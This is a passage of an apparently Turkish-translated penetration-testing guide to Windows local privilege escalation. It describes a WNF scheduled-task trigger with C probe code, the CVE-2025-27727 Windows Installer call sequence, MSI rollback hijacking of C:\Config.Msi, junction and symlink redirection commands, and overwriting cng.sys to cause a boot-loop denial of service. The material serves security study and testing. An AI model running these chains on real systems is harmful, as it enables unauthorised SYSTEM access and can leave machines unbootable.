https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Yönetici Orta Düzeyinden Yüksek Bütünlük Düzeyine / UAC Atlatma

Bütünlük Düzeyleri hakkında **bilgi edinmek için bunu okuyun**:


{{#ref}}
integrity-levels.md
{{#endref}}

Ardından UAC ve UAC atlatmaları hakkında bilgi edinmek için **bunu okuyun:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Dizin Bağlantılarını Sunulan Bir Kök Dizine Yükleme

Bir uygulama, tahmin edilebilir bir yükleme alt dizini oluşturabilir, çağıranın sağladığı dosya adını bu dizine yazabilir ve ardından dosyayı işleyebilir. Düşük ayrıcalıklı bir kullanıcı, sunucu tarafındaki yazma işleminden önce bu alt dizini kaldırıp bir NTFS bağlantısıyla değiştirebiliyorsa, yazma işlemi bağlantıyı izleyerek web üzerinden sunulan bir dizine yönlenebilir. Sunucu bu dosya türünü çalıştırıyorsa, buraya yerleştirilen bir betik web hizmeti kimliğiyle çalışabilir. Bu, uygulamaya özgü bir keyfî yazma sınırıdır; yazılabilir bir yükleme dizini veya mevcut bir bağlantı tek başına bunu kanıtlamaz.

Yükleme işleyicisindeki tam yol oluşturma işlemini ve zamanlamayı, kullanıcının alt dizin üzerindeki etkin silme/oluşturma izinlerini, hedefin etkin ACL'lerini, yazıcının yeniden ayrıştırma noktalarını izleyip izlemediğini ve web sunucusunun hedefteki dosyaları çalıştırıp çalıştırmadığını denetleyin. Yazıcının ve web sunucusunun süreç kimliklerini ayrı ayrı doğrulayın. Pasif envanter, dizin ACL'lerini ve yeniden ayrıştırma meta verilerini gösterebilir; ancak işleyicinin davranışını veya gelecekte gerçekleşebilecek bir bağlantı değişimini ortaya koyamaz. Çalıştırma bir hizmet hesabı altında gerçekleşirse, ayrı bir belirteç ayrıcalığı yolunu değerlendirmeden önce **gerçek süreç belirtecini** inceleyin.

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>WNF ile tetiklenen ayrıcalıklı zamanlanmış görev temizliği

El ile çalıştırmayı reddeden bir zamanlanmış görev yine de ayrıcalıksız bir tetikleyici sunabilir. Ayrıcalıklı bir görevi denetlerken XML’ini dışa aktarın ve görev DACL’sinin, sorumlusunun ve eyleminin yanı sıra **tüm** tetikleyicileri inceleyin. Özellikle bir `WnfStateChangeTrigger`, Windows Bildirim Tesisi (WNF) durumunu adlandırır; bu güvenlik tanımlayıcılı durum geçerli kullanıcının bir güncelleme yayımlamasına izin veriyorsa, kullanıcı, `<AllowStartOnDemand>false</AllowStartOnDemand>`<sup>[[43]](#references)</sup>olmasına rağmen yapılandırılmış kimliği altında görevi dolaylı olarak başlatabilir.

Örneğin, Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` görevi SYSTEM olarak çalışıyor, standart bir kullanıcının WNF durumu `7508BCA32C079E41` için güncelleme göndermesini kabul ediyor ve Recall devre dışı olsa bile `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}` konumunu inceliyordu.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Erişilebilirliği sınamak için `ZwUpdateWnfStateData` işlevini `ntdll.dll` içinden çözümleyin, sekiz baytlık durum adı için boş bir güncelleme gönderin ve dönüş durumunu görevin son çalıştırma verileriyle veya Procmon etkinliğiyle ilişkilendirin. Aşağıdaki basitleştirilmiş yoklama, Recall görevi örneğindeki bayt dizisini kullanır; sınadığınız görev için dışa aktarılan baytları kullanın.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Özyinelemeli temizliği ayrıcalıklı silmeye dönüştürme

İşe yarayan temel unsur yalnızca tetikleyici değil, saldırganın denetimindeki bir dizini kabul eden ayrıcalıklı bir temizleme yordamıdır. İşlemi numaralandırmadan son değişikliğe kadar izleyin: profil/oturum keşfi, joker karakterle seçilen alt öğeler, `SHCreateItemFromParsingName` ve `IFileOperation::DeleteItem`, önceden denetlenmiş bir yol adının daha sonra özyinelemeli olarak taranacağına dair güçlü göstergelerdir. Alt öğeler güvenilir dizin tanıtıcılarına göreli olarak açılıp silinmeden önce doğrulanmıyorsa saldırgan, numaralandırma ile kullanım arasındaki yol çözümlemesini değiştirebilir.<sup>[[43]](#references)</sup>

WNF tetikleyicisini aşağıda açıklanan [oplock, junction ve Object Manager sembolik bağlantı değiştirme](#from-folder-contents-delete-to-system-eop) tekniğiyle birleştirin: oplock, temizleyiciyi meşru alt öğeyi seçtikten sonra duraklatır, ayrıcalıklı silme sürdüğünde korunan hedefe `\RPC Control` üzerinden yönelmesi için yazılabilir üst dizin değiştirilir. Recall zincirinde bu, belgelenmiş MSI geri alma tekniğinin gerektirdiği `C:\Config.Msi` konumunun SYSTEM tarafından silinmesini sağladı.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>İç içe alt öğeler, yüzeysel yeniden ayrıştırma noktası düzeltmelerini aşar

Yalnızca saldırganın denetimindeki kökü ve doğrudan alt öğesini doğrulamak, yol adına dayalı özyinelemeli silmeyi güvenli hâle getirmez. Denetlenen bu nesneleri meşru tutun ve junction/oplock değiştirme işlemini bunların altındaki ek bir alt öğeye taşıyın; `IFileOperation::DeleteItem` sonunda doğrulanmamış alt öğeye ulaşır ve onun yeni hedefini izler. CVE-2026-20941, ilk Recall yaması `UKP` konumunu ve GUID biçimli dizini doğruladıktan sonra eski özyinelemeli silme işlemini koruduğu için, tam olarak bu tür eksik bir düzeltmeden kaynaklandı.<sup>[[43]](#references)</sup>

Güvenli yöntem, **her alt öğeyi** önceden güvenilen bir dizin tanıtıcısına göreli olarak açmak, çözümlenmiş son yolu/nesneyi alıp doğrulamak ve silme durumunu bu doğrulanmış tanıtıcıya uygulamaktır. Bir öneki doğrulayıp ardından yeniden özyinelemeli, yol adına dayalı silmeye dönmeyin. Yama incelemesi sırasında gerçek çağrı noktasındaki yapıları da inceleyin: bu örnekte `OBJECT_ATTRIBUTES` yapısının `NtCreateFile` çağrısındaki çalışma zamanı incelemesi, null olmayan bir `RootDirectory` ve göreli bir `{GUID}\\secure_file.lock` adı olduğunu gösterdi; bu da ikinci bir `FILE_DELETE_ON_CLOSE` temel öğesi bulunduğunu öne süren yanıltıcı derleyici çözümleme çıktısını çürüttü.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>Keyfi Klasör Silme/Taşıma/Yeniden Adlandırmadan SYSTEM Yetki Yükseltmesine

[**Bu blog gönderisinde**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) açıklanan teknik ve istismar kodu [**burada**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs) bulunabilir.<sup>[[31]](#references)[[32]](#references)</sup>

Saldırı, temel olarak Windows Installer’ın geri alma özelliğini kötüye kullanarak kaldırma işlemi sırasında meşru dosyaları kötü amaçlı dosyalarla değiştirmekten ibarettir. Bunun için saldırganın, `C:\Config.Msi` klasörünü ele geçirmek üzere kullanılacak **kötü amaçlı bir MSI yükleyicisi** oluşturması gerekir; bu klasör daha sonra Windows Installer tarafından, diğer MSI paketleri kaldırılırken geri alma dosyalarını depolamak için kullanılacaktır; söz konusu geri alma dosyaları, kötü amaçlı yükü içerecek şekilde değiştirilmiş olacaktır.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Windows Installer COM temizleme yolu enjeksiyonu (CVE-2025-27727)

Düşük ayrıcalıklı bir istemci, `CMsiConfigurationManager` COM nesnesi (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`) üzerinden SYSTEM olarak çalışan `msiexec.exe` hizmetine erişebilir. Tersine mühendislik sonucunda, ilgili `IMsiServer` çağrılarının vtable `0xA0` ofsetindeki `MsiBeginTransactionW`, `0xC8` ofsetindeki `SetEEUIDirectoryAndFilter` ve `0x50` ofsetindeki `CleanupTempPackages` olduğu belirlendi. Bu adlar ve ofsetler tersine mühendislikle belirlenmiştir ve derlemeler arasında değişiklik gösterebilir.<sup>[[41]](#references)</sup>

Yönetici olmayan bir kullanıcı için `SetEEUIDirectoryAndFilter`, yalnızca sağlanan yolu `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` ve `FILE_FLAG_OPEN_REPARSE_POINT` ile açarken çağıran kullanıcının kimliğine bürünür. Bu, çağıranın dizini silebildiğini kanıtlar ve bir yeniden ayrıştırma noktasının izlenmesini önler; ancak sonraki temizleme işlemini denetlenen dosya nesnesine bağlamaz ve dosyanın Windows Installer tarafından oluşturulduğunu kanıtlamaz.**değil** <sup>[[41]](#references)</sup>

`MsiBeginTransactionW` çağrısından sonra `SetEEUIDirectoryAndFilter`, çağıranın filtre bağımsız değişkeninden bağımsız olarak yolu klasör olarak zamanlar. Hizmet, `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages` altında adlandırılmış bir `REG_DWORD` değeri yazar: değer adı, çağıranın denetimindeki yoldur; `0x00000002` verisi ise klasör bayrağıdır. Ardından `CleanupTempPackages(NULL, FALSE)` doğrudan temizleme işlemine geçer. Yükseltilmiş ayrıcalıklarla çalışan işçi süreç, kayıt defteri değerlerini numaralandırır ve klasör girdilerini, yolun kaynağını doğrulamadan özyinelemeli `FDeleteFolder` işlevine iletir. Normal kaldırma başarısız olursa kod ayrıca `LockdownPath` işlevini çağırır, dosya özniteliklerini temizler ve yeniden dener.<sup>[[41]](#references)</sup>

`msi.dll` dosyasından elde edilen asgari çağrı sırası şöyledir:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

İşe yarayan ilkel, bir junction yönlendirmesi değil, yolun yeniden kullanılmasıdır. Saldırganın oluşturduğu bir `C:\Config.Msi` kaydettirin, bunu kaldırın ve Windows Installer'ın daha sonra korumalı geri alma verileriyle aynı yol adını yeniden oluşturmasını sağlayın. Temizleme işlemi, güncelliğini yitirmiş `TempPackages` adına güvenir ve yeni dizini SYSTEM olarak siler. Herhangi bir yeniden ayrıştırma noktası gerekmediğinden bu yöntem, `FILE_FLAG_OPEN_REPARSE_POINT` tarafından amaçlanan sınırı ve yönlendirme güveni azaltımını aşar.<sup>[[41]](#references)</sup>

Bu silme ilkeli aşağıdaki geri alma zincirine uyar: ayrı `Installer\Folders` kaydını koruyun, korumalı `C:\Config.Msi` dizinini silin, bunu NULL DACL ile yeniden oluşturun ve yükleyici DACL'yi sıkılaştırmadan önce `WRITE_DAC` izni verilmiş bir tanıtıcıyı açık tutun. Önceden açılmış tanıtıcı, `NtSetSecurityObject` ile izin veren bir DACL'yi geri yükleyebilir; ardından geri alma sürdürülmeden önce oluşturulan `.rbs` değiştirilebilir.<sup>[[41]](#references)</sup>

Microsoft, yeni özellik geçidi etkin olduğunda `CMsiTransaction::SetEEUIDirectoryAndFilter` işlevinin `ScheduleFileOrFolderDelete` çağırmasını engelleyerek bu yolu düzeltti. COM çağrısı yine de başarı döndürebilir, ancak artık saldırganın denetimindeki yolu `TempPackages` içine yerleştirmez. Yöntemin başarıyla dönmesini yama testi olarak kullanmak yerine Nisan 2025 Windows güvenlik güncelleştirmelerini uygulayın.<sup>[[41]](#references)[[42]](#references)</sup>

Özetlenen teknik şöyledir:

1. **Aşama 1 – Ele geçirme için hazırlık (`C:\Config.Msi` klasörünü boş bırakın)**

- 1\. Adım: MSI’ı yükleyin
    - Yazılabilir bir klasöre (`TARGETDIR`) zararsız bir dosya (ör. `dummy.txt`) yükleyen bir `.msi` oluşturun.
    - Yükleyiciyi **"UAC uyumlu"** olarak işaretleyin; böylece **yönetici olmayan bir kullanıcı** da çalıştırabilir.
    - Yükleme sonrasında dosyanın **tanıtıcısını** açık tutun.

- 2\. Adım: Kaldırma işlemini başlatın
    - Aynı `.msi` dosyasını kaldırın.
    - Kaldırma işlemi dosyaları `C:\Config.Msi` klasörüne taşımaya ve adlarını `.rbf` dosyaları (geri alma yedekleri) olarak değiştirmeye başlar.
    - Dosya `C:\Config.Msi\<random>.rbf` durumuna geçtiğinde algılamak için **açık dosya tanıtıcısını** `GetFinalPathNameByHandle` kullanarak yoklayın.

- 3\. Adım: Özel eşitleme
    - `.msi`, şu işlemi gerçekleştiren bir **özel kaldırma eylemi (`SyncOnRbfWritten`)** içerir:
        - `.rbf` dosyasının yazıldığını bildirir.
        - Ardından kaldırma işlemine devam etmeden önce başka bir olayda **bekler** .

- 4\. Adım: `.rbf` dosyasının silinmesini engelleyin
    - Sinyal geldiğinde `.rbf` dosyasını `FILE_SHARE_DELETE` olmadan **açın** — bu, dosyanın **silinmesini önler**.
    - Ardından kaldırma işleminin tamamlanabilmesi için **geri sinyal gönderin** .
    - Windows Installer `.rbf` dosyasını silemez ve tüm içeriği silemediği için **`C:\Config.Msi` kaldırılmaz**.

- 5\. Adım: `.rbf` dosyasını elle silin
    - Siz (saldırgan), `.rbf` dosyasını elle silin.
    - Artık **`C:\Config.Msi` boştur** ve ele geçirilmek için hazırdır.

> Bu noktada, **`C:\Config.Msi` klasörünü silmek için SYSTEM düzeyindeki rastgele klasör silme güvenlik açığını tetikleyin** .

2. **Aşama 2 – Geri alma betiklerini kötü amaçlı betiklerle değiştirme**

- 6\. Adım: `C:\Config.Msi` klasörünü zayıf ACL’lerle yeniden oluşturun
    - `C:\Config.Msi` klasörünü kendiniz yeniden oluşturun.
    - **Zayıf DACL'ler** (ör. Everyone:F) ayarlayın ve `WRITE_DAC` ile bir tanıtıcıyı **açık tutun** .

- Adım 7: Başka Bir Kurulum Çalıştırın
    - `.msi` dosyasını şu değerlerle yeniden yükleyin:
        - `TARGETDIR`: Yazılabilir konum.
        - `ERROROUT`: Zorunlu bir hatayı tetikleyen değişken.
    - Bu kurulum, `.rbs` ve `.rbf` dosyalarını okuyan **geri alma** işlemini yeniden tetiklemek için kullanılacaktır.

- Adım 8: `.rbs` Dosyasını İzleyin
    - Yeni bir `.rbs` dosyası görünene kadar `ReadDirectoryChangesW` kullanarak `C:\Config.Msi` konumunu izleyin.
    - Dosya adını yakalayın.

- Adım 9: Geri Almadan Önce Eşitleyin
    - `.msi` dosyası şu işlemi yapan bir **özel yükleme eylemi (`SyncBeforeRollback`)** içerir:
        - `.rbs` oluşturulduğunda bir olay sinyali gönderir.
        - Ardından devam etmeden önce **bekler** .

- Adım 10: Zayıf ACL'yi Yeniden Uygulayın
    - `.rbs created` olayını aldıktan sonra:
        - Windows Installer, `C:\Config.Msi` konumuna **güçlü ACL'leri yeniden uygular** .
        - Ancak hâlâ `WRITE_DAC` yetkisine sahip bir tanıtıcınız olduğundan, **zayıf ACL'leri** yeniden uygulayabilirsiniz.

> ACL'ler **yalnızca tanıtıcı açılırken uygulanır**; bu nedenle klasöre yazmaya devam edebilirsiniz.

- Adım 11: Sahte `.rbs` ve `.rbf` Dosyalarını Bırakın
    - `.rbs` dosyasının üzerine, Windows'a şunları yapmasını söyleyen **sahte bir geri alma betiği** yazın:
        - `.rbf` dosyanızı (kötü amaçlı DLL), **ayrıcalıklı bir konuma** (ör. `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`) geri yükleyin.
    - **SYSTEM düzeyinde kötü amaçlı bir yük DLL'si** içeren sahte `.rbf` dosyanızı bırakın.

- Adım 12: Geri Almayı Tetikleyin
    - Yükleyicinin devam etmesi için eşitleme olayını sinyalle tetikleyin.
    - Bir **19 türü özel eylem (`ErrorOut`)** , bilinen bir noktada **yüklemenin kasıtlı olarak başarısız olmasını** sağlayacak şekilde yapılandırılır.
    - Bu, **geri almanın başlamasına** neden olur.

- 13\. adım: SYSTEM DLL'inizi yükler
    - Windows Yükleyicisi:
        - Kötü amaçlı `.rbs` dosyanızı okur.
        - `.rbf` DLL'inizi hedef konuma kopyalar.
    - Artık **SYSTEM tarafından yüklenen bir yoldaki kötü amaçlı DLL'iniz** var.

- Son adım: SYSTEM kodunu çalıştırma
    - Ele geçirdiğiniz DLL'i yükleyen güvenilir bir **otomatik yükseltilen ikili dosyayı** (ör. `osk.exe`) çalıştırın.
    - **İşte oldu**: Kodunuz **SYSTEM olarak** çalıştırılır.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Rastgele Dosya Silme/Taşıma/Yeniden Adlandırmadan SYSTEM EoP'ye

Ana MSI geri alma tekniği (bir önceki), **bir klasörün tamamını** (ör. `C:\Config.Msi`) silebildiğinizi varsayar. Peki ya güvenlik açığınız yalnızca **rastgele dosyaları silmeye** izin veriyorsa?

**NTFS iç işleyişinden** yararlanabilirsiniz: her klasörün şu adlı gizli bir alternatif veri akışı vardır:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Bu akış, klasörün **dizin meta verilerini** depolar.

Dolayısıyla, bir klasörün **`::$INDEX_ALLOCATION` akışını silerseniz** , NTFS klasörün tamamını dosya sisteminden **kaldırır** .

Bunu şu standart dosya silme API'lerini kullanarak yapabilirsiniz:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Bir *dosya* silme API'sini çağırıyor olsanız da **klasörün kendisini siler**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Klasör İçeriğini Silmeden SYSTEM EoP'ye
Peki ya temel işleviniz rastgele dosya/klasörleri silmenize izin vermiyor, ancak **saldırganın kontrolündeki bir klasörün içeriğini silmenize izin veriyorsa**?

1. 1\. adım: Yem klasörünü ve dosyasını ayarlama
- Oluşturun: `C:\temp\folder1`
- İçine: `C:\temp\folder1\file1.txt`

2. 2\. adım: `file1.txt` üzerinde bir **oplock** ayarlama
- Oplock, ayrıcalıklı bir işlem `file1.txt` dosyasını silmeye çalıştığında yürütmeyi **duraklatır** .

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. 3\. Adım: SYSTEM işlemini tetikleyin (ör. `SilentCleanup`)
- Bu işlem klasörleri (ör. `%TEMP%`) tarar ve içeriklerini silmeye çalışır.
- `file1.txt` dosyasına ulaştığında **oplock tetiklenir** ve denetimi geri çağrınıza devreder.

4. 4\. Adım: Oplock geri çağrısının içinde – silme işlemini yönlendirin

- Seçenek A: `file1.txt` dosyasını başka bir yere taşıyın
    - Bu, oplock'u bozmadan `folder1` klasörünü boşaltır.
    - `file1.txt` dosyasını doğrudan silmeyin — bu, oplock'u vaktinden önce serbest bırakır.

- Seçenek B: `folder1` klasörünü bir **junction**'a dönüştürün:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Seçenek C: `\RPC Control` içinde bir **sembolik bağlantı** oluşturun:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Bu, klasör meta verilerini depolayan NTFS iç akışını hedefler — onu silmek klasörü siler.

5. 5\. Adım: Oplock'u serbest bırakın
- SYSTEM işlemi devam eder ve `file1.txt` dosyasını silmeye çalışır.
- Ancak artık junction + sembolik bağlantı nedeniyle, aslında şunu siler:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Sonuç**: `C:\Config.Msi`, SYSTEM tarafından silinir.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>İstenilen Klasör Oluşturmadan Kalıcı Hizmet Engellemeye

**İstediğiniz bir klasörü SYSTEM/yönetici olarak oluşturmanıza** olanak tanıyan bir ilkelden yararlanın — **dosya yazamasanız** veya **zayıf izinler ayarlayamasanız** bile.

**Önemli bir Windows sürücüsünün** adıyla bir **klasör** (dosya değil) oluşturun; örneğin:
```
C:\Windows\System32\cng.sys
```

- Bu yol normalde `cng.sys` çekirdek modu sürücüsüne karşılık gelir.
- Bunu önceden **bir klasör olarak oluşturursanız**, Windows önyükleme sırasında gerçek sürücüyü yükleyemez.
- Ardından Windows, önyükleme sırasında `cng.sys` dosyasını yüklemeye çalışır.
- Klasörü görür, **gerçek sürücüyü çözümlendiremez** ve **çöker ya da önyüklemeyi durdurur**.
- **Geri dönüş seçeneği** yoktur ve harici müdahale (ör. önyükleme onarımı veya diske erişim) olmadan **kurtarma** mümkün değildir.

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Ayrıcalıklı günlük/yedekleme yollarından ve OM sembolik bağlantılarından istenilen dosyanın üzerine yazmaya / önyükleme hizmet engellemeye

Bir **ayrıcalıklı hizmet** , **yazılabilir bir yapılandırmadan** okuduğu bir yola günlükleri/dışa aktarımları yazdığında, ayrıcalıklı yazmayı istenilen dosyanın üzerine yazmaya dönüştürmek için bu yolu **Object Manager sembolik bağlantıları + NTFS bağlama noktaları** ile yönlendirin (SeCreateSymbolicLinkPrivilege olmadan **bile** ).<sup>[[15]](#references)</sup>

**Gereksinimler**
- Hedef yolu saklayan yapılandırma dosyası saldırgan tarafından yazılabilir olmalıdır (örn. `%ProgramData%\...\.ini`).
- `\RPC Control` konumuna bir bağlama noktası ve bir OM dosya sembolik bağlantısı oluşturabilme (James Forshaw [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- Bu yola yazma işlemi gerçekleştiren ayrıcalıklı bir işlem (günlük, dışa aktarma, rapor).

**Örnek saldırı zinciri**
1. Ayrıcalıklı günlük hedefini kurtarmak için yapılandırma dosyasını okuyun; ör. `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` `C:\ProgramData\ICONICS\IcoSetup64.ini` içinde.
2. Yolu yönetici yetkisi olmadan yönlendirin:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Ayrıcalıklı bileşenin günlüğe yazmasını bekleyin (örn. yönetici "test SMS'i gönder" işlemini tetikler). Yazma işlemi artık `C:\Windows\System32\cng.sys` konumuna yapılır.
4. Üzerine yazılan hedefi (hex/PE ayrıştırıcısı kullanarak) inceleyip bozulmayı doğrulayın; yeniden başlatma, Windows'un değiştirilmiş sürücü yolunu yüklemesini zorlar → **önyükleme döngüsü DoS'u**. Bu yöntem, ayrıcalıklı bir hizmetin yazmak üzere açacağı korumalı herhangi bir dosyaya da uygulanabilir.

> `cng.sys` normalde `C:\Windows\System32\drivers\cng.sys` konumundan yüklenir; ancak `C:\Windows\System32\cng.sys` konumunda bir kopyası varsa önce oradan yüklenmesi denenebilir. Bu da bozuk verileri güvenilir bir DoS hedefi hâline getirir.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Yüksek Bütünlük'ten Sistem'e**

### <span class="translation-source-anchor" id="new-service"></span>**Yeni hizmet**

Zaten Yüksek Bütünlük düzeyinde bir işlem çalıştırıyorsanız, **SYSTEM'e giden yol** kolay olabilir: yalnızca **yeni bir hizmet oluşturup çalıştırmanız** yeterlidir:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Hizmet ikilisini oluştururken geçerli bir hizmet olduğundan veya ikilinin gerekli işlemleri hızlıca gerçekleştirdiğinden emin olun; geçerli bir hizmet değilse 20 saniye içinde sonlandırılır.

### AlwaysInstallElevated

Yüksek Bütünlük düzeyindeki bir işlemden **AlwaysInstallElevated kayıt defteri girdilerini etkinleştirmeyi** deneyebilir ve bir ters kabuk yükünü _**.msi**_ sarmalayıcı kullanarak **kurabilirsiniz** .\
[İlgili kayıt defteri anahtarları ve bir _.msi_ paketinin nasıl yükleneceği hakkında daha fazla bilgi burada.](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Yüksek Bütünlük + SeImpersonate ayrıcalığından Sistem'e

**Şu kodu** [**burada bulabilirsiniz**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>SeDebug + SeImpersonate'ten tam belirteç ayrıcalıklarına

Bu belirteç ayrıcalıklarına sahipseniz (muhtemelen bunu zaten Yüksek Bütünlük düzeyinde çalışan bir işlemde bulursunuz), SeDebug ayrıcalığıyla (korumalı işlemler hariç) **neredeyse tüm işlemleri açabilir** , işlemin **belirteç kopyasını** alabilir ve bu belirteçle **istediğiniz bir işlemi oluşturabilirsiniz**.\
Bu teknik kullanılırken genellikle **tüm belirteç ayrıcalıklarına sahip SYSTEM hesabıyla çalışan herhangi bir işlem seçilir** (_evet, tüm belirteç ayrıcalıklarına sahip olmayan SYSTEM işlemleri de bulabilirsiniz_).\
**Şu kodun** [**önerilen tekniği uygulayan bir örneğini burada bulabilirsiniz**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**Adlandırılmış Kanallar**

Meterpreter, `getsystem` içinde yükseltme yapmak için bu tekniği kullanır. Bu teknik, **bir kanal oluşturup ardından bu kanala yazmak için bir hizmet oluşturmayı/kötüye kullanmayı** içerir. Ardından, **`SeImpersonate`** ayrıcalığını kullanarak kanalı oluşturan **sunucu** , kanal istemcisinin (hizmetin) **belirteci taklit edebilir** ve SYSTEM ayrıcalıkları elde edebilir.\
İsterseniz [**adlandırılmış kanallar hakkında daha fazla bilgi edinmek için bunu okuyun**](#named-pipe-client-impersonation).\
Adlandırılmış kanalları kullanarak yüksek bütünlük düzeyinden System'e nasıl geçileceğine dair bir örnek okumak istiyorsanız, [**bunu okuyun**](from-high-integrity-to-system-with-name-pipes.md).

### <span class="translation-source-anchor" id="dll-hijacking"></span>DLL Ele Geçirme

**İşlem** tarafından **yüklenen** bir DLL'yi **ele geçirmeyi** başarırsanız, bu işlem **SYSTEM** olarak çalışıyorsa bu izinlerle rastgele kod çalıştırabilirsiniz. Bu nedenle DLL ele geçirme, bu tür ayrıcalık yükseltmeleri için de kullanışlıdır; ayrıca, **yüksek bütünlük düzeyindeki bir işlemden gerçekleştirilmesi çok daha kolaydır** , çünkü DLL yüklemek için kullanılan klasörlerde **yazma izinleri** bulunur.\
**Dll ele geçirme hakkında daha fazla bilgi edinebilirsiniz** [**buradan öğrenin**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Yönetici veya Ağ Hizmeti'nden System'e**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>LOCAL SERVICE veya NETWORK SERVICE'den tam ayrıcalıklara

**Oku:** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>Daha fazla yardım

[Sabit impacket ikilileri](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>Kullanışlı araçlar

**Windows'ta yerel ayrıcalık yükseltme vektörlerini aramak için en iyi araç:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PS**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- Yanlış yapılandırmaları ve hassas dosyaları denetler (**[**buraya bakın**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**). Tespit edildi.**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- Olası yanlış yapılandırmaları kontrol edin ve bilgi toplayın (**[**buradan kontrol edin**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)).\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- Yanlış yapılandırmaları denetler**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- PuTTY, WinSCP, SuperPuTTY, FileZilla ve RDP'de kaydedilmiş oturum bilgilerini çıkarır. Yerel makinede -Thorough kullanın.**\
